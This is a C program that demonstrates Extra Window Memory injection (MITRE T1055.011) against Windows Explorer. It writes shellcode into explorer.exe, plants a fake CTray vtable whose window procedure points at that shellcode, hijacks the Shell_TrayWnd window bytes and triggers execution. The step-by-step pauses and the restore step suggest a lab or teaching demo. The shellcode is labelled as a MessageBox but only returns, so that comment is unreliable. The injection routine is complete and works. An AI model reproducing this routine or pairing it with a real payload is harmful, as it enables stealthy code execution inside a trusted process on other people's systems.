/**
 * Extra Window Memory (EWM) Injection
 */

#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

 // CTray object structure for Explorer's Shell_TrayWnd
typedef struct _ctray_vtable {
    ULONG_PTR vTable;    // Pointer to virtual function table
    ULONG_PTR AddRef;    // First function in the vTable
    ULONG_PTR Release;   // Second function in the vTable
    ULONG_PTR WndProc;   // Third function (window procedure)
} CTray;

// x64 shellcode for showing a MessageBox
unsigned char x64_msgbox_shellcode[] = {
    0xEB, 0x0E,                               // jmp   +0x0E (→ landing zone)

    /* -----------  embedded ASCII text  ----------- */
    'E','W','M',' ','I','n','j','e','c','t','i','o','n',0x00,

    /* ------ landing zone: executes after jump ---- */
    0x48, 0x31, 0xC0,                         // xor   rax,rax   (set return value = 0)
    0xC3                                      // ret             (return to Explorer)
};
const SIZE_T x64_msgbox_shellcode_len = sizeof(x64_msgbox_shellcode);
// Function to pause execution until user presses Enter
void waitForUserInput(const char* message) {
    printf("\n=================================================\n");
    printf("%s\n", message);
    printf("Press Enter to continue...");
    printf("\n=================================================\n");
    getchar();
}

// Proper implementation of Extra Window Memory Injection following Odzhan's approach
BOOL ExtraWindowMemoryInjection() {
    HWND explorerWindow;
    DWORD explorerPid;
    HANDLE hProcess;
    LPVOID shellcodeAddress, dataStructAddress;
    CTray ctray = { 0 };
    ULONG_PTR originalCTray;
    SIZE_T bytesWritten, bytesRead;

    // 1. Find Explorer's main window (Shell_TrayWnd)
    explorerWindow = FindWindow("Shell_TrayWnd", NULL);
    if (explorerWindow == NULL) {
        printf("Could not find Explorer's Shell_TrayWnd window\n");
        return FALSE;
    }

    printf("Found Explorer's Shell_TrayWnd window: 0x%p\n", explorerWindow);

    // 2. Get Explorer's process ID
    GetWindowThreadProcessId(explorerWindow, &explorerPid);
    printf("Explorer process ID: %d\n", explorerPid);

    waitForUserInput("About to open Explorer process and read window data");

    // 3. Open Explorer process with necessary access rights
    hProcess = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, explorerPid);
    if (hProcess == NULL) {
        printf("Failed to open Explorer process. Error: %d\n", GetLastError());
        return FALSE;
    }

    // 4. Save the original window bytes value (pointer to CTray)
    originalCTray = GetWindowLongPtr(explorerWindow, 0);
    if (originalCTray == 0 && GetLastError() != 0) {
        printf("Failed to get window bytes. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("Original window bytes value: 0x%p\n", (void*)originalCTray);

    // 5. Read the current CTray object from Explorer (just the vTable pointer)
    if (!ReadProcessMemory(hProcess, (LPCVOID)originalCTray, &ctray, sizeof(ULONG_PTR), &bytesRead)) {
        printf("Failed to read CTray vTable pointer. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("CTray vTable address: 0x%p\n", (void*)ctray.vTable);

    // 6. Read the vTable entries (AddRef, Release, WndProc)
    if (!ReadProcessMemory(hProcess, (LPCVOID)ctray.vTable, &ctray.AddRef, sizeof(ULONG_PTR) * 3, &bytesRead)) {
        printf("Failed to read vTable entries. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("Original AddRef: 0x%p\n", (void*)ctray.AddRef);
    printf("Original Release: 0x%p\n", (void*)ctray.Release);
    printf("Original WndProc: 0x%p\n", (void*)ctray.WndProc);

    waitForUserInput("About to allocate memory for shellcode in Explorer");

    // 7. Allocate RWX memory for shellcode in Explorer
    shellcodeAddress = VirtualAllocEx(
        hProcess,
        NULL,
        sizeof(x64_msgbox_shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (shellcodeAddress == NULL) {
        printf("Failed to allocate memory for shellcode. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("Shellcode allocated at: 0x%p\n", shellcodeAddress);

    // 8. Write shellcode to Explorer
    if (!WriteProcessMemory(
        hProcess,
        shellcodeAddress,
        x64_msgbox_shellcode,
        sizeof(x64_msgbox_shellcode),
        &bytesWritten
    )) {
        printf("Failed to write shellcode. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, shellcodeAddress, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    waitForUserInput("About to allocate memory for CTray structure");

    // 9. Allocate RW memory for the new CTray object
    dataStructAddress = VirtualAllocEx(
        hProcess,
        NULL,
        sizeof(CTray),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (dataStructAddress == NULL) {
        printf("Failed to allocate memory for CTray object. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, shellcodeAddress, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("CTray structure allocated at: 0x%p\n", dataStructAddress);

    // 10. Construct and write the new CTray structure to Explorer
    // Set vTable to point to our own table inside the data structure
    ctray.vTable = (ULONG_PTR)dataStructAddress + sizeof(ULONG_PTR);
    // Only change WndProc to point to our shellcode
    ctray.WndProc = (ULONG_PTR)shellcodeAddress;

    // Write the complete CTray structure to the target process
    if (!WriteProcessMemory(
        hProcess,
        dataStructAddress,
        &ctray,
        sizeof(CTray),
        &bytesWritten
    )) {
        printf("Failed to write CTray object. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, shellcodeAddress, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, dataStructAddress, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    waitForUserInput("About to modify window bytes to point to our fake CTray object");

    // 11. Replace window bytes to point to fake CTray
    SetWindowLongPtr(explorerWindow, 0, (LONG_PTR)dataStructAddress);
    if (GetLastError() != 0) {
        printf("Failed to set window bytes. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, shellcodeAddress, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, dataStructAddress, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("Window bytes updated to point to our fake CTray object.\n");

    // 12. Trigger execution by posting a message to the window
    // Using WM_NULL as a safer alternative that's less likely to cause issues
    printf("Triggering execution with WM_NULL message...\n");
    PostMessage(explorerWindow, WM_NULL, 0, 0);

    // Wait a brief moment for the message to be processed
    Sleep(100);

    waitForUserInput("Shellcode should have executed. Press Enter to restore original state");

    // 13. Restore original window bytes immediately
    if (SetWindowLongPtr(explorerWindow, 0, originalCTray) == 0 && GetLastError() != 0) {
        printf("Warning: Failed to restore original window bytes. Error: %d\n", GetLastError());
    }
    else {
        printf("Restored original window bytes to 0x%p\n", (void*)originalCTray);
    }

    // Brief pause to let the window stabilize
    Sleep(100);

    waitForUserInput("About to clean up allocated memory");

    // 14. Clean up allocated memory
    VirtualFreeEx(hProcess, shellcodeAddress, 0, MEM_RELEASE);
    VirtualFreeEx(hProcess, dataStructAddress, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    return TRUE;
}

int main() {
    printf("Extra Window Memory (EWM) Injection - T1055.011\n");
    printf("This will inject into Explorer's Shell_TrayWnd window\n\n");

    // Clear any existing input
    fflush(stdin);

    if (ExtraWindowMemoryInjection()) {
        printf("\nEWM Injection completed successfully!\n");
    }
    else {
        printf("\nEWM Injection failed.\n");
    }

    printf("\nPress Enter to exit...");
    getchar();

    return 0;
}